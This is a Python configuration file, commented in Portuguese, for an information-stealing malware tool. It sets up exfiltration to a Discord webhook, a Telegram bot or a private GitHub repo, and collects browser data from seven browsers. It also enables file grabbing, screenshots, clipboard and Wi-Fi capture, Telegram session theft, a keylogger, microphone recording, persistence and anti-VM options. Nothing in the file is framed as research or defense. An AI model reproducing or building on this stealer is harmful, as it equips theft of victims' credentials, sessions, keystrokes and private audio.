"""toda a configuração do stealer fica aqui."""

import json
import os
import sys

CONFIG = {
    #  canais de exfiltração (ative em "channels")
    "channels": ["discord"],

    "webhook": "https://discord.com/api/webhooks/SEU_ID/SEU_TOKEN",

    "telegram": {
        "token": "",
        "chat_id": "",
    },

    # exfiltra direto pro seu repo (privado) — bom pra arquivos grandes
    "github": {
        "token": "ghp_xxxxxxxxxxxxxxxxxxxx",
        "repo": "seu-usuario/stealer-logs",
        "branch": "main",
        "path_prefix": "logs",
    },

    #  coleta 
    "target_browsers": ["Chrome", "Edge", "Brave", "Opera", "Opera GX", "Vivaldi", "Firefox"],
    "grab_files": True,
    "max_file_mb": 2,
    "max_total_mb": 40,
    "screenshot": True,
    "clipboard": True,
    "wifi": True,
    "telegram_tdata": True,

    # módulos extras 
    "keylogger": True,
    "keylogger_seconds": 45,
    "audio": True,
    "audio_seconds": 10,
    "audio_device": None,      # None = WAVE_MAPPER; ou índice de audio.devices()
    "processes": True,
    "report": True,            # gera report.html dentro do pacote
    "open_report": False,      # abre o html ao final

    #  comportamento
    "persistence": True,
    "anti_vm": False,
    "hide_console": False,
    "single_instance": True,
    "zip_password": "",
}


def _root() -> str:
    if getattr(sys, "frozen", False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


ROOT = _root()


def _apply_overrides() -> None:
    """config.local.json (gerado pelo painel) sobrepõe os defaults. Fora do git."""
    path = os.path.join(ROOT, "config.local.json")
    if not os.path.isfile(path):
        return
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        for key, value in data.items():
            if key in CONFIG:
                CONFIG[key] = value
    except Exception:
        pass


_apply_overrides()